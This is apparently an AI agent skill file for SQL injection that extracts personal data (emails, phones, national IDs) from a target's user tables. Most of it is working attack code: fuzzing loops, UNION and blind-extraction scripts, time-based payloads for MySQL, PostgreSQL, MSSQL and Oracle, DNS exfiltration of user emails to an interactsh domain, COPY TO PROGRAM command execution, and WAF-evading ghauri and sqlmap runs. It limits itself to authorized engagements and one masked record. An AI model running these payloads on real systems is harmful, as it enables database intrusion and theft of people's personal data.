---
name: sqli-pii
description: "Invoke this skill when the task is extracting user PII via SQL injection on an authorized target: union-based extraction of users/customers tables, blind boolean/time-based extraction of phone numbers and national IDs, out-of-band DNS exfiltration with interactsh, second-order SQLi in stored input, JSON parameter injection in modern APIs, DB-specific techniques (MySQL LOAD_FILE, PostgreSQL COPY, MSSQL xp_cmdshell, Oracle UTL_HTTP), ghauri for WAF-bypassing automated extraction. Bug bounty and authorized engagement use only."
---

# SQL Injection for PII Extraction

Under an **authorized** engagement, exploit SQL injection vulnerabilities to extract user PII from the database. The goal is to prove the vulnerability and its severity by retrieving one or two records containing real user fields (phone, email, national ID, address). Stop after confirming one record — do not dump entire tables.

## Boundaries

| Allowed | Prohibited |
|---|---|
| Proving SQL injection exists and reading one user record | Dumping entire user tables or extracting datasets of real users |
| Identifying table/column names to show PII is reachable | Exporting database credentials and reusing them elsewhere |
| Using sqlmap/ghauri with `--stop-at-first-match` to limit extraction | Running automated tools without row limits |

## Phase 1: Discover injection points and DB type

```bash
TARGET="https://target.example.com"
SESSION="<your-session-cookie>"

# Quick injection test on common parameters
for param in id user_id order_id search q category page; do
    for payload in "'" '"' "1'" "1'--" "1 AND 1=1--" "1 AND 1=2--"; do
        encoded=$(python3 -c "import urllib.parse; print(urllib.parse.quote('${payload}'))")
        resp=$(curl -s "${TARGET}/api/items?${param}=${encoded}" -H "Cookie: session=${SESSION}" -w "\n%{http_code}")
        code=$(echo "$resp" | tail -1)
        body=$(echo "$resp" | head -1)
        # DB errors reveal injection point and DB type
        if echo "$body" | grep -qiE "mysql|mariadb|syntax error|You have an error in your SQL"; then
            echo "MySQL/MariaDB injection: ${param}=${payload}"
        elif echo "$body" | grep -qiE "postgresql|pg_|SQLSTATE"; then
            echo "PostgreSQL injection: ${param}=${payload}"
        elif echo "$body" | grep -qiE "mssql|microsoft sql|unclosed quotation|OLE DB"; then
            echo "MSSQL injection: ${param}=${payload}"
        elif echo "$body" | grep -qiE "oracle|ORA-[0-9]{5}"; then
            echo "Oracle injection: ${param}=${payload}"
        fi
    done
done
```

## Phase 2: Union-based extraction — enumerate user tables

```bash
TARGET="https://target.example.com"
SESSION="<your-session-cookie>"
INJECT_PARAM="id"
INJECT_ENDPOINT="${TARGET}/api/items"

# Step 1: Find column count with ORDER BY
for n in $(seq 1 20); do
    resp=$(curl -s "${INJECT_ENDPOINT}?${INJECT_PARAM}=1 ORDER BY ${n}--" -H "Cookie: session=${SESSION}")
    if echo "$resp" | grep -qiE "unknown column|ORDER BY clause|invalid column"; then
        echo "Column count: $((n-1))"
        COLS=$((n-1))
        break
    fi
done

# Step 2: Union-based data extraction (MySQL)
# List all tables
NULL_COLS=$(python3 -c "print(','.join(['NULL']*${COLS:-5}))")
curl -s "${INJECT_ENDPOINT}?${INJECT_PARAM}=0 UNION SELECT ${NULL_COLS// NULL,NULL/,table_name,table_schema} FROM information_schema.tables--" \
    -H "Cookie: session=${SESSION}" | python3 -c "
import sys, re
data = sys.stdin.read()
tables = re.findall(r'(user|customer|member|account|person|patient|employee|contact|order|kyc)', data, re.I)
print('PII-related tables found:', list(set(tables)))
"

# Step 3: Get columns of users table
curl -s "${INJECT_ENDPOINT}?${INJECT_PARAM}=0 UNION SELECT NULL,column_name,NULL FROM information_schema.columns WHERE table_name='users'--" \
    -H "Cookie: session=${SESSION}" | python3 -c "
import sys, re
data = sys.stdin.read()
cols = re.findall(r'(?:phone|email|mobile|id_card|national|passport|address|name|dob|birth|gender|ssn|bank)', data, re.I)
print('PII columns:', list(set(cols)))
"

# Step 4: Extract one record (do not extract more)
curl -s "${INJECT_ENDPOINT}?${INJECT_PARAM}=0 UNION SELECT NULL,CONCAT(email,0x7c,phone,0x7c,national_id),NULL FROM users LIMIT 1--" \
    -H "Cookie: session=${SESSION}" | python3 -c "
import sys, re
data = sys.stdin.read()
# Find pipe-delimited extracted record
match = re.search(r'[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}\|[\d+]+\|[\d]+', data)
if match:
    parts = match.group().split('|')
    email = parts[0][:3] + '***' + parts[0][parts[0].index('@'):]
    phone = parts[1][:4] + '****'
    nid = parts[2][:4] + '****' if len(parts) > 2 else 'N/A'
    print(f'PII confirmed: email={email} phone={phone} national_id={nid}')
"
```

## Phase 3: Blind boolean-based PII extraction

```bash
TARGET="https://target.example.com"
SESSION="<your-session-cookie>"
INJECT_ENDPOINT="${TARGET}/api/user"

# Check if blind SQLi is possible — different response for true/false
TRUE_RESP=$(curl -s "${INJECT_ENDPOINT}?id=1 AND 1=1--" -H "Cookie: session=${SESSION}" | wc -c)
FALSE_RESP=$(curl -s "${INJECT_ENDPOINT}?id=1 AND 1=2--" -H "Cookie: session=${SESSION}" | wc -c)
echo "True response size: $TRUE_RESP | False response size: $FALSE_RESP"
# Significant size difference → blind SQLi confirmed

# Python blind extraction script
python3 - << 'PYEOF'
import requests, string

TARGET = "https://target.example.com"
SESSION = "<your-session-cookie>"
ENDPOINT = f"{TARGET}/api/user"
TRUE_SIZE = 500  # update with actual true response size

def check(condition):
    r = requests.get(f"{ENDPOINT}?id=1 AND ({condition})--",
                     cookies={"session": SESSION}, timeout=10)
    return len(r.text) > TRUE_SIZE * 0.9  # allow 10% variance

def extract_string(query, max_len=50):
    result = ""
    charset = string.ascii_letters + string.digits + "@._+-"
    for pos in range(1, max_len):
        # Binary search for each character
        lo, hi = 32, 127
        while lo < hi:
            mid = (lo + hi) // 2
            if check(f"ASCII(SUBSTRING(({query}),{pos},1))>{mid}"):
                lo = mid + 1
            else:
                hi = mid
        if lo == 32:
            break
        result += chr(lo)
        print(f"  Position {pos}: {result}")
    return result

print("Extracting first user email from users table...")
email = extract_string("SELECT email FROM users LIMIT 1")
print(f"Extracted: {email[:3]}***{email[email.find('@'):]}")
PYEOF
```

## Phase 4: Time-based blind SQLi

```bash
TARGET="https://target.example.com"
SESSION="<your-session-cookie>"

# MySQL time-based: SLEEP(5) confirms SQLi
time curl -s "${TARGET}/api/user?id=1 AND SLEEP(5)--" -H "Cookie: session=${SESSION}" -o /dev/null
# If ~5 second delay → MySQL time-based blind SQLi confirmed

# PostgreSQL: pg_sleep(5)
time curl -s "${TARGET}/api/user?id=1; SELECT pg_sleep(5)--" -H "Cookie: session=${SESSION}" -o /dev/null

# MSSQL: WAITFOR DELAY
time curl -s "${TARGET}/api/user?id=1; WAITFOR DELAY '0:0:5'--" -H "Cookie: session=${SESSION}" -o /dev/null

# Oracle: SELECT 1 FROM dual WHERE DBMS_PIPE.RECEIVE_MESSAGE(('a'),5)=1
time curl -s "${TARGET}/api/user?id=1 AND 1=(SELECT 1 FROM dual WHERE DBMS_PIPE.RECEIVE_MESSAGE(chr(1),5)=1)--" \
    -H "Cookie: session=${SESSION}" -o /dev/null
```

## Phase 5: Out-of-band exfiltration via DNS (MySQL → interactsh)

```bash
# Start interactsh-client first
interactsh-client -server oast.pro &
COLLAB_DOMAIN="<your-id>.oast.pro"

TARGET="https://target.example.com"
SESSION="<your-session-cookie>"

# MySQL load_file with UNC path (Windows server) or DNS lookup
# Sends data as subdomain → captured by interactsh
PAYLOAD="1 AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT CONCAT(email,0x2e,'${COLLAB_DOMAIN}') FROM users LIMIT 1)))--"
curl -s "${TARGET}/api/user?id=${PAYLOAD}" -H "Cookie: session=${SESSION}" > /dev/null

# PostgreSQL: DNS lookup via dblink_connect or copy to
PAYLOAD_PG="1; COPY (SELECT email FROM users LIMIT 1) TO PROGRAM 'nslookup $(echo \$email).${COLLAB_DOMAIN}'--"

# MSSQL: xp_dirtree for UNC DNS lookup
PAYLOAD_MSSQL="1; EXEC master..xp_dirtree '\\\\$(SELECT email FROM users)..${COLLAB_DOMAIN}\\a'--"

echo "Check interactsh-client for DNS callbacks containing extracted email"
```

## Phase 6: JSON body SQLi (modern REST APIs)

```bash
TARGET="https://target.example.com"
SESSION="<your-session-cookie>"

# Many APIs use JSON body — SQLi in JSON values
for payload in \
    '{"id": "1 OR 1=1--"}' \
    '{"id": "1'"'"' OR '"'"'1'"'"'='"'"'1"}' \
    '{"user_id": 1, "extra": "1 UNION SELECT null,email,phone FROM users--"}' \
    '{"search": "test'"'"' UNION SELECT username,password,email FROM users--"}'; do
    
    echo "=== Testing: $(echo $payload | head -c 50) ==="
    curl -s -X POST "${TARGET}/api/search" \
        -H "Cookie: session=${SESSION}" \
        -H "Content-Type: application/json" \
        -d "$payload" | python3 -c "
import sys, re
d = sys.stdin.read()
emails = re.findall(r'[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}', d)
phones = re.findall(r'\+?[\d]{10,15}', d)
if emails or phones: print('PII found! emails:', emails[:3], 'phones:', phones[:3])
" 2>/dev/null
done
```

## Phase 7: ghauri — WAF-bypassing automated extraction

```bash
TARGET="https://target.example.com"
SESSION="<your-session-cookie>"
INJECT_URL="${TARGET}/api/user?id=1"

# ghauri is more WAF-evasive than sqlmap and handles modern APIs better
ghauri -u "$INJECT_URL" \
    --cookie "session=${SESSION}" \
    --dbs \
    --level 3 \
    --batch 2>/dev/null

# Once DB identified, dump PII table (stop at first record)
ghauri -u "$INJECT_URL" \
    --cookie "session=${SESSION}" \
    -D target_db \
    -T users \
    -C email,phone,national_id \
    --dump \
    --start 1 --stop 2 \
    --batch 2>/dev/null | python3 -c "
import sys, re
data = sys.stdin.read()
for line in data.split('\n'):
    emails = re.findall(r'[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+', line)
    if emails:
        masked = emails[0][:3] + '***' + emails[0][emails[0].find('@'):]
        print(f'Record: {masked}')
        break
"

# sqlmap equivalent (existing tool)
sqlmap -u "$INJECT_URL" \
    --cookie "session=${SESSION}" \
    --tables \
    --batch \
    --level 3 \
    --risk 2 \
    --tamper=space2comment,between \
    2>/dev/null | grep -E "users|customer|member|account"
```

## Phase 8: Second-order SQLi

```bash
# Second-order: input is stored safely, but executed unsafely later
# Common locations: username in profile, company name in settings

TARGET="https://target.example.com"
SESSION="<your-session-cookie>"

# Step 1: Register/update with SQLi payload as username
SQLI_USERNAME="admin'-- -"
curl -s -X PUT "${TARGET}/api/user/profile" \
    -H "Cookie: session=${SESSION}" \
    -H "Content-Type: application/json" \
    -d "{\"username\": \"${SQLI_USERNAME}\"}" | jq .

# Step 2: Trigger the vulnerable query that uses the stored username
# (e.g., search by username, generate a report, export data)
curl -s "${TARGET}/api/admin/user-report?username=${SQLI_USERNAME}" \
    -H "Cookie: session=${SESSION}" | jq .

# Step 3: If the query breaks or returns unexpected data → second-order SQLi
# Try UNION payload stored as username
UNION_PAYLOAD="' UNION SELECT null,email,phone FROM users LIMIT 1-- -"
curl -s -X PUT "${TARGET}/api/user/profile" \
    -H "Cookie: session=${SESSION}" \
    -H "Content-Type: application/json" \
    -d "{\"username\": \"${UNION_PAYLOAD}\"}" | jq .

curl -s "${TARGET}/api/admin/user-report" \
    -H "Cookie: session=${SESSION}" | jq .
```

## Tools

| Tool | Use | Notes |
|------|-----|-------|
| curl + jq | Manual injection probing and response inspection | Always available |
| sqlmap | Automated detection and schema enumeration | Available in image |
| ghauri | WAF-bypassing automated extraction, modern APIs | Available after rebuild |
| python3 | Blind boolean/time extraction automation | Always available |
| interactsh-client | Out-of-band DNS exfiltration proof | Available in image |
| nuclei | SQLi detection templates | `nuclei -t vulnerabilities/sqli/` |

## Completion self-check

- [ ] All URL parameters, JSON body fields, and HTTP headers were tested for SQLi.
- [ ] DB type was fingerprinted (MySQL/PostgreSQL/MSSQL/Oracle).
- [ ] Union-based, blind boolean, and time-based techniques were attempted.
- [ ] JSON body injection was tested on API endpoints.
- [ ] Second-order injection was tested on stored input fields (username, bio, etc.).
- [ ] ghauri or sqlmap was run with `--stop` limits to prevent full table dump.
- [ ] Evidence includes the injection payload, endpoint, and one masked record confirming PII access.
- [ ] No full table dumps were performed; maximum 2 confirming records extracted.
